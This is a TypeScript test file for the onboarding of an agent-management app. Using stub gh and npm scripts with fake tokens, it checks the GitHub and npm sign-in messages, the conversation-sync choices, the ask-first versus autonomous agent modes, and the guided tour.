// A stand-in for gh: its device sign-in prints the code and the address the way gh 2.x does, waits for the code to
// be « typed » (a file), then answers as signed in.
function fakeGh() {
  const bin = fs.mkdtempSync(path.join(os.tmpdir(), 'fake-gh-'))
  const typed = path.join(bin, 'typed')
  fs.writeFileSync(path.join(bin, 'gh'), `#!/bin/sh
case "$1 $2" in
"auth login")
  echo "$*" >"${bin}/login-args"
  echo "! First copy your one-time code: AB12-CD34" >&2
  echo "Open this URL to continue in your web browser: https://github.com/login/device" >&2
  while [ ! -f "${typed}" ]; do sleep 0.05; done
  [ "$(cat "${typed}")" = ok ] ;;
"api user") [ -f "${typed}" ] && echo alex ;;
"auth token") [ -f "${typed}" ] && echo gho_fromGhItself0123456789 ;;
"auth setup-git") touch "${bin}/setup-git" ;;
*) exit 1 ;;
esac
`, { mode: 0o755 })
  const before = process.env.PATH
  process.env.PATH = `${bin}${path.delimiter}${before}`
  return { bin, typed, restore: () => (process.env.PATH = before) }
}
describe('GitHub, by talking (the vault needs it once)', () => {
  const until = async (ok: () => boolean) => {
    for (let i = 0; i < 100 && !ok(); i++) await new Promise((r) => setTimeout(r, 50))
    expect(ok()).toBe(true)
  }

  it('one sentence with the code and the github.com/login/device link; once typed, weevboss is told and carries on', async () => {
    auth.ready = true
    const gh = fakeGh()
    try {
      const { it: s, handoff, texts } = make()
      expect(await s.githubDevice()).toBe('posted')
      // One link: its tap copies the code and opens GitHub's page (src/ui/living-link.tsx). The code stays readable.
      expect(texts()).toEqual(['Sign in to your GitHub, just once: [open GitHub’s page](/#open=https%3A%2F%2Fgithub.com%2Flogin%2Fdevice&copy=AB12-CD34) and paste the code, already copied by that tap: **AB12-CD34** (valid 15 minutes). I’ll carry on as soon as it’s done.'])
      expect(fs.readFileSync(path.join(gh.bin, 'login-args'), 'utf8').trim()).toBe('auth login --hostname github.com --git-protocol https --web --scopes workflow')
      // Asked again while it waits: the same sentence, not a second code.
      expect(await s.githubDevice()).toBe('posted')
      expect(texts()).toHaveLength(1)
      expect(handoff).not.toHaveBeenCalled()
      fs.writeFileSync(gh.typed, 'ok')
      await until(() => handoff.mock.calls.length === 1)
      const [said, brief] = handoff.mock.calls[0] as unknown as string[]
      expect(said).toBe('GitHub is connected.')
      expect(brief).toContain('GitHub is signed in on this machine now (alex)')
      expect(brief).toContain('never mention it')
      // No button, no command for the person, and the generic « GitHub plugged in » line is not added on top.
      expect(texts()).toHaveLength(1)
      expect(texts()[0]).not.toMatch(/\[\[setup:|`/)
      await until(() => fs.existsSync(path.join(gh.bin, 'setup-git')))
    } finally {
      gh.restore()
    }
  })

  it('a sign-in that does not finish says so in one sentence; nothing to do when GitHub is already signed in', async () => {
    auth.ready = true
    const gh = fakeGh()
    try {
      const { it: s, handoff, texts } = make()
      expect(await s.githubDevice()).toBe('posted')
      fs.writeFileSync(gh.typed, 'expired')
      // (« api user » answers now, but gh itself gave up: the code was never accepted.)
      await until(() => texts().length === 2)
      expect(texts()[1]).toBe('GitHub didn’t sign in (no answer). Tell me when you want to try again.')
      expect(handoff).not.toHaveBeenCalled()
      const done = make({}, state({ github: { installed: true, logged: true, login: 'alex' } }))
      expect(await done.it.githubDevice()).toBe('signed-in')
      expect(done.texts()).toHaveLength(2)
    } finally {
      gh.restore()
    }
  })
})

describe('nothing typed that weevils can get: GitHub and npm sign in by a link', () => {
  const until = async (ok: () => boolean) => {
    for (let i = 0; i < 100 && !ok(); i++) await new Promise((r) => setTimeout(r, 50))
    expect(ok()).toBe(true)
  }
  // A stand-in for npm: its web sign-in prints the address the way npm 10 does, waits for the page to be approved (a
  // file), then leaves its token where npm keeps it.
  function fakeNpm() {
    const bin = fs.mkdtempSync(path.join(os.tmpdir(), 'fake-npm-'))
    const done = path.join(bin, 'approved')
    fs.writeFileSync(path.join(bin, 'npm'), `#!/bin/sh
case "$1" in
  whoami) [ "$(cat "${done}" 2>/dev/null)" = ok ] && echo alex ;;
  login)
    echo "$*" >"${bin}/login-args"
    echo "npm notice Log in on https://registry.npmjs.org/"
    echo "Login at:"
    echo "https://www.npmjs.com/login?next=/login/cli/0a1b2c3d-0000-4000-8000-000000000000"
    echo "Press ENTER to open in the browser..."
    while [ ! -f "${done}" ]; do sleep 0.05; done
    if [ "$(cat "${done}")" = ok ]; then echo "//registry.npmjs.org/:_authToken=npm_fromTheSignIn0123" >>"$HOME/.npmrc"; else echo "npm error the sign-in link expired" >&2; exit 1; fi ;; # gitleaks:allow a fake for the test
  *) exit 1 ;;
esac
`, { mode: 0o755 })
    const before = process.env.PATH
    process.env.PATH = `${bin}${path.delimiter}${before}`
    return { bin, done, restore: () => (process.env.PATH = before) }
  }

  it('« weevils setup npm »: one link, nothing to copy back, and weevils says when it is done', async () => {
    auth.ready = true
    const npm = fakeNpm()
    try {
      const { it: s, texts } = make()
      expect(await s.npmLogin()).toBe('posted')
      expect(texts()).toEqual(['Sign in to npm, just once: open [npm’s sign-in page](https://www.npmjs.com/login?next=/login/cli/0a1b2c3d-0000-4000-8000-000000000000) and approve. Nothing to copy or type: I’ll tell you as soon as it’s done.'])
      expect(fs.readFileSync(path.join(npm.bin, 'login-args'), 'utf8').trim()).toBe('login --auth-type=web --registry=https://registry.npmjs.org/')
      // Asked again while it waits (the link in weevboss's words, /#do=npm): the same sentence, not a second sign-in.
      expect(await s.act('npm')).toBe(true)
      expect(texts()).toHaveLength(1)
      // A token asked for meanwhile is not a field either: it waits for this very sign-in.
      expect(await s.askKey('NPM_TOKEN', 'agent')).toBe('link')
      fs.writeFileSync(npm.done, 'ok')
      await until(() => texts().length === 3)
      expect(texts()[1]).toBe('npm is connected (alex): I can publish your packages.')
      expect(texts()[2]).toBe('npm token saved on this machine (never shown). The agent that asked for it can use it.')
      expect(fs.readFileSync(process.env.WEEVILS_CONFIG!, 'utf8')).toContain('NPM_TOKEN=npm_fromTheSignIn0123\n') // gitleaks:allow a fake for the test
      // Signed in already: nothing to open, said once.
      expect(await s.npmLogin()).toBe('signed-in')
    } finally {
      npm.restore()
      fs.rmSync(path.join(process.env.HOME!, '.npmrc'), { force: true })
    }
  })

  it('a sign-in link that died says so, with one link to start again', async () => {
    auth.ready = true
    const npm = fakeNpm()
    try {
      const { it: s, texts } = make()
      expect(await s.npmLogin()).toBe('posted')
      fs.writeFileSync(npm.done, 'expired')
      await until(() => texts().length === 2)
      expect(texts()[1]).toBe('npm didn’t sign in (the sign-in link expired). [Try again](/#do=npm)')
    } finally {
      npm.restore()
    }
  })

  it('the GitHub block is its sign-in link, never a token to create and paste', async () => {
    auth.ready = true
    const gh = fakeGh()
    try {
      const { it: s, texts } = make()
      // No field opens (false), and what is said is the link.
      expect(await s.ask('github')).toBe(false)
      expect(texts()).toHaveLength(1)
      expect(texts()[0]).toContain('[open GitHub’s page](/#open=')
      expect(texts()[0]).not.toMatch(/token|\[\[setup:/)
      const { FIELDS } = await import('../shared/setup.ts')
      expect(FIELDS.github).toBeUndefined()
    } finally {
      fs.writeFileSync(gh.typed, 'expired')
      gh.restore()
    }
  })

  it('a GitHub token an agent needs: the same link, then the token gh holds is saved under its name', async () => {
    auth.ready = true
    const gh = fakeGh()
    try {
      const { it: s, texts } = make()
      expect(await s.askKey('GITHUB_TOKEN', 'agent')).toBe('link')
      expect(texts()).toHaveLength(1)
      fs.writeFileSync(gh.typed, 'ok')
      await until(() => /^GITHUB_TOKEN=gho_fromGhItself0123456789$/m.test(fs.readFileSync(process.env.WEEVILS_CONFIG!, 'utf8')))
      expect(texts()).toContain('GitHub token saved on this machine (never shown). The agent that asked for it can use it.')
      expect(texts().join('\n')).not.toContain('gho_')
    } finally {
      gh.restore()
    }
  })
})

describe('the connector, by talking', () => {
  it('turned on at once and kept on, with the address and the clicks for both chat apps', async () => {
    auth.ready = true
    const connectorOn = vi.fn()
    const { it: s, texts } = make({ connectorOn })
    expect(await s.ask('connector')).toBe(false)
    expect(connectorOn).toHaveBeenCalledTimes(1)
    expect(fs.readFileSync(process.env.WEEVILS_CONFIG!, 'utf8')).toContain('WEEVILS_CONNECTOR=1')
    const said = texts().at(-1)!
    expect(said).toContain('`https://weevils.example.com/mcp`')
    expect(said).toContain('Claude.ai: Settings → Connectors → Add custom connector')
    expect(said).toContain('ChatGPT: Settings → Apps & Connectors')
    expect(said).toContain('access code')
    delete process.env.WEEVILS_CONNECTOR
  })

  it('not reachable over public https: one sentence on what it needs, nothing turned on', async () => {
    auth.ready = true
    const connectorOn = vi.fn()
    const { it: s, texts } = make({ connectorOn }, state({ reach: 'local', https: false, url: 'http://127.0.0.1:4179' }))
    await s.ask('connector')
    expect(connectorOn).not.toHaveBeenCalled()
    expect(texts().at(-1)).toContain('only reach me at a public https address')
  })
})

describe('agents ask before acting: what weevboss’s turn cannot run goes to a session', () => {
  const mac = () => state({ machine: { ...machine, kind: 'laptop' as const, mac: true, os: 'macOS 15.1', sshTarget: 'user@mac' }, reach: 'local', https: false, url: 'http://127.0.0.1:4179', sudo: 'password', pkg: 'brew' })
  it('ask mode: the job opens a session, and weevboss says so in one sentence', async () => {
    auth.ready = true
    const { it: s, handoff, delegate, texts } = make({}, mac())
    await s.ask('reach')
    expect(handoff).not.toHaveBeenCalled()
    expect(delegate).toHaveBeenCalledTimes(1)
    expect((delegate.mock.calls[0] as unknown as string[])[0]).toBe('Make me reachable from anywhere with Tailscale.')
    expect(texts().at(-1)).toBe('I’ve handed it to an agent: it asks for your OK in the app before each step.')
  })

  it('bypass mode: weevboss does it in its own turn', async () => {
    auth.ready = true
    process.env.WEEVILS_SAFE = '0'
    const { it: s, handoff, delegate } = make({}, mac())
    await s.ask('reach')
    expect(delegate).not.toHaveBeenCalled()
    expect(handoff).toHaveBeenCalledTimes(1)
  })
})

describe('the sync said by weevils, then the server offer', () => {
  it('the lines, with their links in the sentence (never a button)', () => {
    const t = withLang('en', () => ({ start: tr(M).syncStart, done: tr(M).syncDone(340), one: tr(M).syncDone(1), offer: tr(M).vpsOffer('your Mac') }))
    expect(t.start).toBe('GitHub is connected ✓ I’m putting your conversations safely on it, encrypted: you pick them up from any machine, even if you change subscription.')
    expect(t.done).toBe('[[win]]**Done**: your 340 conversations are yours now, safe on your GitHub. 🎉 Keep your [recovery code](/#do=recovery) somewhere safe: with it, a new machine gets everything back.')
    expect(t.one).toContain('your conversation is yours now')
    // Why a VPS (r962): it stays on 24/7, and weevils moves sessions between machines and accounts.
    expect(t.offer).toBe('One thing to know: when your Mac sleeps, your agents stop. A **VPS** is a rented computer that stays on 24/7, for about €5 a month: start a job in the evening, it’s done when you wake up. And weevils links your machines and accounts: a session moves from your Mac to the server, from one Claude account to another, without losing anything.\n\n[Set it up](/#do=server) (10 minutes, I do it all) · [later](/#do=later)')
    expect(withLang('fr', () => tr(M).vpsOffer('ton Mac'))).toContain('reste allumé 24 h/24, pour environ 5 € par mois')
    for (const x of Object.values(t)) expect(x).not.toMatch(/\[\[setup:/)
  })
  it('the server is offered only to a machine that is not on day and night', () => {
    expect(offersServer({ kind: 'laptop', alwaysOn: false })).toBe(true)
    expect(offersServer({ kind: 'desktop', alwaysOn: null })).toBe(true)
    expect(offersServer({ kind: 'desktop', alwaysOn: true })).toBe(false)
    expect(offersServer({ kind: 'vps', alwaysOn: true })).toBe(false)
    expect(offersServer({ kind: 'server', alwaysOn: null })).toBe(false)
  })
})

// 2026-11-29, a new user's Mac: weevils took an old trace for a sign-in, so no sign-in step; then each reply was Claude
// Code's raw « Not logged in · Please run /login », « /login » typed in the chat did nothing, and the server offer came
// before weevils had answered once. Claude Code itself now says whether it is signed in (server/claude-credentials.ts).
describe('Claude not really signed in', () => {
  const pc = { os: 'mac' as const, mobile: false, standalone: false }
  const laptop = { ...machine, kind: 'laptop' as SetupState['machine']['kind'], mac: true, alwaysOn: false }
  const asked = (handoff: ReturnType<typeof vi.fn>, delegate: ReturnType<typeof vi.fn>) => [...handoff.mock.calls, ...delegate.mock.calls].map((c) => (c as unknown as string[])[0])

  it('the hello: its first screen is the « connect your Claude » step with the sign-in link, nothing else first', async () => {
    const { it: s, texts } = make({}, state({ claude: { installed: true, logged: false }, machine: laptop }))
    await s.welcome(pc)
    expect(texts().at(-1)).toContain('1. Open [Claude’s sign-in page](https://claude.ai/oauth/authorize?code=abc) and accept.')
    expect(texts().join('\n')).not.toMatch(/€5|VPS\*\*/)
  })

  it('a turn refused for its login: one plain line, the sign-in link, the message kept and started once signed in', async () => {
    auth.ready = true
    const { it: s, texts, handoff, delegate } = make({}, state({ claude: { installed: true, logged: true }, machine: laptop }))
    await s.welcome(pc)
    // Claude Code refused the turn: the caller noted it (claudeRefused), weevboss says it in plain words.
    auth.ready = false
    const st = state({ claude: { installed: true, logged: false }, machine: laptop })
    vi.spyOn(s, 'detect').mockResolvedValue(st)
    await s.signInLost('claude', 'can you add a system theme to my weevils?')
    expect(texts().slice(-2)).toEqual([
      'Claude isn’t signed in on this computer, so I couldn’t answer you. Sign it in just below: I’ll pick your message up as soon as it’s done.',
      'Open [Claude’s sign-in page](https://claude.ai/oauth/authorize?code=abc), accept, then paste the code it shows here.',
    ])
    for (const t of texts()) expect(t).not.toMatch(/Not logged in|run \/login/)
    // The code pasted in the chat: signed in, then the message left unanswered goes to weevboss.
    auth.pending = { url: 'https://claude.ai/oauth/authorize?code=abc' }
    await s.offline('Xy7_aBcDeFgHiJkLmNoPqRsTuV#st4te-123')
    expect(auth.submitted).toEqual(['Xy7_aBcDeFgHiJkLmNoPqRsTuV#st4te-123'])
    expect(texts()).toContain('[[win]]**Claude is connected** ✓ I’m starting what you asked.')
    expect(asked(handoff, delegate)).toEqual(['can you add a system theme to my weevils?'])
  })

  it('a refused turn with no message of theirs (weevboss woke on its own): the line says it could not work, nothing kept', async () => {
    const { it: s, texts } = make({}, state({ claude: { installed: true, logged: false } }))
    await s.signInLost('claude')
    expect(texts().at(-2)).toBe('Claude isn’t signed in on this computer, so I couldn’t work. Sign it in just below.')
    expect(texts().at(-1)).toContain('[Claude’s sign-in page]')
  })

  it('« /login » typed in the chat: the same sign-in, its link in the chat', async () => {
    expect(['/login', ' /login ', '/LOGIN', '/login\n\n⟦weevils — context⟧'].map(isLoginCommand)).toEqual([true, true, true, true])
    expect(['/login please', 'how do I /login?', '/logout', 'login'].map(isLoginCommand)).toEqual([false, false, false, false])
    const { it: s, texts } = make({}, state({ claude: { installed: true, logged: false } }))
    await s.loginAgain('/login')
    expect(texts().slice(-2)).toEqual(['/login', 'Open [Claude’s sign-in page](https://claude.ai/oauth/authorize?code=abc), accept, then paste the code it shows here.'])
  })

  it('the server offer waits until weevils has done something for them: not on a turn refused, not on old sessions', async () => {
    auth.ready = true
    let worked = false
    const thread = { lastAt: 0, working: false, lastUserAt: 0 }
    const { it: s, texts } = make({ worked: () => worked, devices: () => 2, push: () => 1, thread: () => thread }, state({ github: { installed: true, logged: true }, machine: laptop }))
    await s.welcome(pc)
    // The pass done, the features tried, GitHub in, the phone and notifications on: next would be the server.
    Object.assign((s as unknown as { p: { marks: Record<string, number> } }).p.marks, { 'want:said': 1, 'convs:done': 1, 'repos:done': 1, 'pass:done': 1, 'feat:side': 1, 'try:asks': 1, 'try:morning': 1, 'feat:foryou': 1, 'feat:account': 1 })
    expect(await s.act('toured')).toBe(true)
    expect(texts().at(-1)).not.toMatch(/€5/)
    const t0 = Date.now()
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 120_000)
    thread.lastUserAt = t0 + 60_000
    await (s as unknown as { watch: () => Promise<void> }).watch()
    expect(texts().join('\n')).not.toMatch(/€5/)
    // weevboss answered for real: now it may come.
    worked = true
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 600_000)
    thread.lastUserAt = t0 + 500_000
    await (s as unknown as { watch: () => Promise<void> }).watch()
    expect(texts().at(-1)).toMatch(/^One thing to know: when your Mac sleeps, your agents stop\. A \*\*VPS\*\*/)
    vi.restoreAllMocks()
  })
})

// The journey after the hello (server/journey.ts, docs/onboarding.md): the tour, one step at a time when the thread is
// calm, a milestone per step passed with one example to try, then at most one discovery a day through weevboss.
describe('the journey', () => {
  const pc = { os: 'linux' as const, mobile: false, standalone: false }
  type Inner = { watch: () => Promise<void>; p: { firstRun?: { at: number; turns: number }; marks: Record<string, number> } }
  const inner = (s: unknown) => s as Inner

  it('the tour finished: the next step at once, by what it lets them do', async () => {
    auth.ready = true
    const { it: s, texts } = make()
    await s.welcome(pc)
    expect(await s.act('toured')).toBe(true)
    expect(texts().at(-1)).toBe('That’s it, you know your way around. Next step, [connect your GitHub](/#do=github): your agents save your code to it, privately.')
    expect(await s.act('tourskip')).toBe(true)
    expect(texts().at(-1)).toBe('No problem: ask me for the tour anytime.')
  })

  it('one step at a time, to someone here, only once the thread is calm and weevboss idle; two passed by and weevils stops', async () => {
    auth.ready = true
    const thread = { lastAt: Date.now(), working: false, lastUserAt: 0 }
    const { it: s, texts } = make({ thread: () => thread }, state({ github: { installed: true, logged: true } }))
    await s.welcome(pc)
    const n = texts().length
    await inner(s).watch()
    expect(texts()).toHaveLength(n)
    const t0 = Date.now()
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 120_000)
    thread.working = true
    await inner(s).watch()
    expect(texts()).toHaveLength(n)
    thread.working = false
    // Nobody wrote since the hello: nothing piles up in an empty thread.
    await inner(s).watch()
    expect(texts()).toHaveLength(n)
    // They answered the question in their own words: the pass goes on (no conversation to bring, GitHub in, no project:
    // each said or done at once), then its end.
    thread.lastUserAt = t0 + 1000
    await inner(s).watch()
    expect(texts().slice(-2)).toEqual(['**Step 3 of 3: your projects.** No project yet: the first one gets its private repository on your GitHub as soon as it’s made.', '[[win]]**The essentials are in place** ✓ Tell me what you want to do, on any of your projects.'])
    // Nobody wrote since: nothing.
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 300_000)
    const quiet = texts().length
    await inner(s).watch()
    expect(texts()).toHaveLength(quiet)
    // They wrote: the phone comes next, then notifications passed by, then the phone passed by: weevils stops.
    thread.lastUserAt = t0 + 250_000
    await inner(s).watch()
    expect(texts().at(-1)).toBe('Next, your phone: start a job on the train, answer an agent from the couch. [Put weevils on your phone](/#do=phone): one QR code to scan, 30 seconds.')
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 500_000)
    thread.lastUserAt = t0 + 450_000
    await inner(s).watch()
    expect(texts().at(-1)).toMatch(/^Next step, \[turn on notifications\]\(\/#do=push\)/)
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 700_000)
    thread.lastUserAt = t0 + 650_000
    const before = texts().length
    await inner(s).watch()
    expect(texts()).toHaveLength(before)
    vi.restoreAllMocks()
  })

  it('milestones: the phone (a second device), notifications; each a win with one example to try', async () => {
    auth.ready = true
    let devices = 1
    // GitHub already in (its sign-in in the pass is its own test): only the milestones here.
    const { it: s, texts } = make({ devices: () => devices, thread: () => ({ lastAt: Date.now(), working: false }) }, state({ github: { installed: true, logged: true } }))
    await s.welcome(pc)
    devices = 2
    await inner(s).watch()
    expect(texts().at(-1)).toBe('[[win]]**weevils is on your phone**: your agents in your pocket, ask and answer from anywhere. Try it: [what are my agents up to?](/#do=try.status)')
    expect(s.messages().at(-1)?.win).toMatchObject({ kind: 'step', id: 'step:phone' })
    await inner(s).watch()
    expect(texts().filter((t) => t.includes('on your phone**'))).toHaveLength(1)
    s.done('push')
    expect(texts().at(-1)).toMatch(/^\[\[win\]\]\*\*Notifications are on\*\*: .*\[ping me when a one-minute job is done\]\(\/#do=try\.ping\)$/)
    s.done('push')
    expect(texts().at(-1)).toBe('Notifications are on for this device.')
  })

  it('an example tapped goes to weevboss as the person’s own request, with its brief; an unknown one does nothing', async () => {
    auth.ready = true
    const { it: s, handoff, delegate } = make()
    await s.welcome(pc)
    expect(await s.act('try.notes')).toBe(true)
    expect(handoff).toHaveBeenCalledWith('Make me a small notes app', expect.stringMatching(/^The user tapped an example to try/))
    expect(delegate).not.toHaveBeenCalled()
    expect(await s.act('try.rmrf')).toBe(false)
  })

  it('from the next day, weevboss’s hidden block may carry one discovery; never on the first day, never once one was given', async () => {
    auth.ready = true
    const { it: s } = make()
    await s.welcome(pc)
    expect(s.contextFor()).not.toContain('one discovery for the user today')
    inner(s).p.firstRun!.at = Date.now() - 30 * 3600_000
    for (const k of Object.keys(inner(s).p.marks)) inner(s).p.marks[k] -= 30 * 3600_000
    expect(s.contextFor()).toContain('one discovery for the user today, at most')
    s.mark('discover:github')
    expect(s.contextFor()).not.toContain('one discovery for the user today')
  })
})

// Agents work on their own by default (server/agent-launch.ts): a new install hears it once, when they can act, with
// « Ask me first » as a link in the sentence (never a button, never a blocking step).
describe('how agents work, said once on a new install', () => {
  const pc = { os: 'linux' as const, mobile: false, standalone: false }
  const AUTONOMY = 'Your agents work on their own, without asking at each command. Rather check first? [Ask me first](/#do=ask).'

  it('ready at the hello: right after it; the link switches every machine to asking, and says so', async () => {
    auth.ready = true
    process.env.WEEVILS_SAFE = '0'
    const askFirst = vi.fn(() => true)
    const { it: s, texts } = make({ askFirst })
    await s.welcome(pc)
    // The hello (3 messages), the question, then how agents work.
    expect(texts()).toHaveLength(5)
    expect(texts()[3]).toMatch(/^What do you mostly want to do with weevils\?/)
    expect(texts()[4]).toBe(AUTONOMY)
    expect(await s.act('ask')).toBe(true)
    expect(askFirst).toHaveBeenCalledTimes(1)
    expect(texts().at(-1)).toBe('Got it: your agents ask before acting, you answer from the app. Change it any time in your factory.')
    expect(withLang('fr', () => tr(M).autonomy)).toBe('Tes agents travaillent seuls, sans te demander à chaque commande. Tu préfères valider avant ? [Me demander d’abord](/#do=ask).')
    for (const l of ['fr', 'en'] as const) expect(withLang(l, () => tr(M).autonomy)).not.toMatch(/\[\[setup:/)
  })

  it('signed in later: after the first milestone, once', async () => {
    delete process.env.WEEVILS_SAFE
    const { it: s, texts } = make({ askFirst: () => true }, state({ claude: { installed: true, logged: false } }))
    await s.welcome(pc)
    expect(texts()).not.toContain(AUTONOMY)
    auth.pending = { url: 'https://claude.ai/oauth/authorize?code=abc' }
    await s.offline('Xy7_aBcDeFgHiJkLmNoPqRsTuV#st4te-123')
    expect(texts().at(-3)).toMatch(/^\[\[win\]\]\*\*Claude is connected\*\*/)
    expect(texts().at(-2)).toMatch(/^What do you mostly want to do with weevils\?/)
    expect(texts().at(-1)).toBe(AUTONOMY)
    ;(s as unknown as { wonBrain: (n: string, j: boolean) => void }).wonBrain('Claude', false)
    expect(texts().filter((t) => t === AUTONOMY)).toHaveLength(1)
  })

  it('never where agents ask already (an earlier choice, root), nor on a machine that is not the main one', async () => {
    auth.ready = true
    process.env.WEEVILS_SAFE = '1'
    const asking = make({ askFirst: () => true })
    await asking.it.welcome(pc)
    expect(asking.texts()).not.toContain(AUTONOMY)
    process.env.WEEVILS_SAFE = '0'
    const secondary = make({})
    await secondary.it.welcome(pc)
    expect(secondary.texts()).not.toContain(AUTONOMY)
    // The link where it cannot apply (root, another machine): nothing done, nothing said.
    expect(await secondary.it.act('ask')).toBe(false)
    expect(await make({ askFirst: () => false }).it.act('ask')).toBe(false)
  })
})

// The weevils pass (r961, r965): right after the hello, three steps to put the person's work in order, each from what
// weevils finds, each answered by a tap; weevils itself chains them, never a model.
describe('the weevils pass', () => {
  const pc = { os: 'linux' as const, mobile: false, standalone: false }
  type Inner = { p: { githubLogged?: boolean; marks: Record<string, number> }; githubInPass(): Promise<void> }
  const inner = (s: unknown) => s as Inner
  const CONVS = { claude: 300, codex: 40, total: 340, oldest: Date.parse('2025-03-02'), sinceCount: 120 }
  const SINCE = /since [A-Z][a-z]+( \d{4})?/
  const LIST = [
    { key: 'claude:a1', tool: 'claude' as const, id: 'a1', title: 'Fix the shop checkout', project: 'shop', at: Date.parse('2026-12-01'), size: 10, file: '/c/shop/a1.jsonl' },
    { key: 'claude:b2', tool: 'claude' as const, id: 'b2', title: 'Invoices export', project: 'books', at: Date.parse('2026-11-20'), size: 10, file: '/c/books/b2.jsonl' },
    { key: 'codex:c3', tool: 'codex' as const, id: 'c3', title: 'Old blog theme', project: 'blog', at: Date.parse('2025-04-02'), size: 10, file: '/x/rollout-c3.jsonl' },
  ]

  it('the question, keeping the conversations (since a date), GitHub to keep them, the projects tidied, then its end', async () => {
    auth.ready = true
    const { it: s, texts, handoff, consent, store } = make({ convStats: async () => CONVS, repos: () => [{ name: 'shop', dir: '/nonexistent/shop' }] })
    await s.welcome(pc)
    expect(texts()[1]).toMatch(/^On your VPS, I can see \*\*340 conversations\*\* with your agents, going back to March 2025\. Let me put it all in order here, in \*\*3 steps\*\*/)
    expect(texts().at(-1)).toMatch(/^What do you mostly want to do with weevils\?/)
    // Nothing kept before the answer.
    expect(consent).not.toHaveBeenCalled()
    // The answer, tapped: said back, then step 2 at once: what it is for, where it goes, then the choice.
    expect(await s.act('want.projects')).toBe(true)
    expect(texts().at(-2)).toBe('Got it: we put your conversations and projects in order, and you pick up where you left off.')
    expect(texts().at(-1)).toMatch(/^\*\*Step 2 of 3: keep your conversations\.\*\* I find \*\*340\*\* on your VPS \(Claude Code and Codex\)\. Once synced, they’re all kept and you can pick any of them up again, with any agent, on any machine\. They’re stored encrypted in a private repository on your GitHub: nobody else can read them\.\n\n/)
    // « since September » on 2026-12-04: three months back, the year added when it is not this one.
    expect(texts().at(-1)).toMatch(/\[Sync everything\]\(\/#do=convs\.all\) · \[since [A-Z][a-z]+( \d{4})?\]\(\/#do=convs\.since\) \(120\) · \[pick conversations\]\(\/#do=convs\.pick\) · \[not now\]\(\/#do=convs\.skip\)$/)
    expect(consent).not.toHaveBeenCalled()
    // A second answer changes nothing.
    expect(await s.act('want.always')).toBe(true)
    expect(texts().filter((t) => t.startsWith('Got it: we'))).toHaveLength(1)
    // Since September: exactly that is kept (weevilsd starts copying it), GitHub comes next, to keep them.
    expect(await s.act('convs.since')).toBe(true)
    expect(consent).toHaveBeenCalledTimes(1)
    expect(store.c).toMatchObject({ mode: 'since', since: sinceChoice(), by: 'person' })
    expect(texts().at(-2)).toMatch(new RegExp(`^Got it: I’ll sync the ones ${SINCE.source} \\(120\\), and new ones as they come\\.$`))
    expect(texts().at(-1)).toBe('To keep them on your GitHub, [connect it](/#do=github): one code to copy, nothing else to type. No account? You can create one in a minute on the same page.')
    // Tapped again (the links stay in the thread): nothing more.
    expect(await s.act('convs.since')).toBe(true)
    expect(await s.act('convs.pick')).toBe(true)
    expect(consent).toHaveBeenCalledTimes(1)
    // GitHub in: step 3, from what git says of each project.
    inner(s).p.githubLogged = true
    await inner(s).githubInPass()
    expect(texts().at(-1)).toMatch(/^\*\*Step 3 of 3: your projects\.\*\* Of your project, 1 has no GitHub repository\. I can tidy them/)
    expect(await s.act('repos.list')).toBe(true)
    expect(texts().at(-1)).toBe('- **shop**: no GitHub repository\n\n[Tidy them](/#do=repos.tidy) · [skip](/#do=repos.skip)')
    expect(await s.act('repos.tidy')).toBe(true)
    expect(handoff).toHaveBeenCalledWith('Tidy my projects: a private GitHub repository for each, and the work in progress saved.', expect.stringContaining('- shop: no GitHub repository'))
    expect(texts().slice(-2)).toEqual([
      'On it: an agent tidies all of this, privately. You can follow its session, and I’ll tell you when it’s done.',
      '[[win]]**The essentials are in place** ✓ Tell me what you want to do, on any of your projects.',
    ])
    expect(s.messages().at(-1)?.win).toMatchObject({ kind: 'step', id: 'step:pass' })
    // Said once.
    await inner(s).githubInPass()
    expect(texts().filter((t) => t.includes('essentials are in place'))).toHaveLength(1)
  })

  it('everything: all of them kept, and new ones as they come', async () => {
    auth.ready = true
    const { it: s, texts, store } = make({ convStats: async () => CONVS })
    await s.welcome(pc)
    await s.act('want.phone')
    expect(await s.act('convs.all')).toBe(true)
    expect(store.c).toMatchObject({ mode: 'all', by: 'person' })
    expect(store.c?.since).toBeUndefined()
    expect(store.c?.picked).toBeUndefined()
    expect(texts()).toContain('Got it: I’ll sync your 340 conversations, and new ones as they come.')
  })

  it('pick conversations: the list (title, folder, date), then exactly the ones ticked are kept', async () => {
    auth.ready = true
    const { it: s, texts, consent, store } = make({ convStats: async () => CONVS, convList: () => LIST })
    await s.welcome(pc)
    await s.act('want.projects')
    expect(await s.act('convs.pick')).toBe(true)
    // The list comes under the message; nothing is kept yet.
    expect(texts().at(-1)).toBe('Tap the ones to keep, then **Sync**. [[setup:sync]]')
    expect(consent).not.toHaveBeenCalled()
    expect(s.convsList()).toEqual({
      items: LIST.map(({ key, title, project, at, tool }) => ({ key, title, project, at, tool })),
      kept: null,
      picked: [],
    })
    // Keys this machine does not list are left out; none at all: nothing written.
    expect(await s.convsPicked(['claude:nope'])).toBe(false)
    expect(consent).not.toHaveBeenCalled()
    expect(await s.convsPicked(['claude:a1', 'codex:c3', 'claude:nope', 'claude:a1'])).toBe(true)
    expect(store.c).toMatchObject({ mode: 'pick', picked: ['/c/shop/a1.jsonl', '/x/rollout-c3.jsonl'], by: 'person' })
    expect(texts().at(-2)).toBe('Got it: I’ll sync these 2 conversations, and new ones as they come.')
    expect(texts().at(-1)).toMatch(/^To keep them on your GitHub, \[connect it\]/)
    expect(s.convsList()).toMatchObject({ kept: 'pick', picked: ['claude:a1', 'codex:c3'] })
    // Asked once: a second list changes nothing.
    expect(await s.convsPicked(['claude:b2'])).toBe(true)
    expect(consent).toHaveBeenCalledTimes(1)
  })

  it('not now: nothing kept, GitHub alone never starts a sync; tidy before GitHub waits for it', async () => {
    auth.ready = true
    const { it: s, texts, handoff, consent } = make({ convStats: async () => CONVS, repos: () => [{ name: 'shop', dir: '/nonexistent/shop' }] })
    await s.welcome(pc)
    await s.act('want.projects')
    await s.act('convs.skip')
    expect(consent).not.toHaveBeenCalled()
    expect(texts().slice(-2)).toEqual([
      'All right: nothing is copied. Whenever you want, it’s in Settings, under Conversations.',
      'Next step, [connect your GitHub](/#do=github): your agents save your code to it, privately.',
    ])
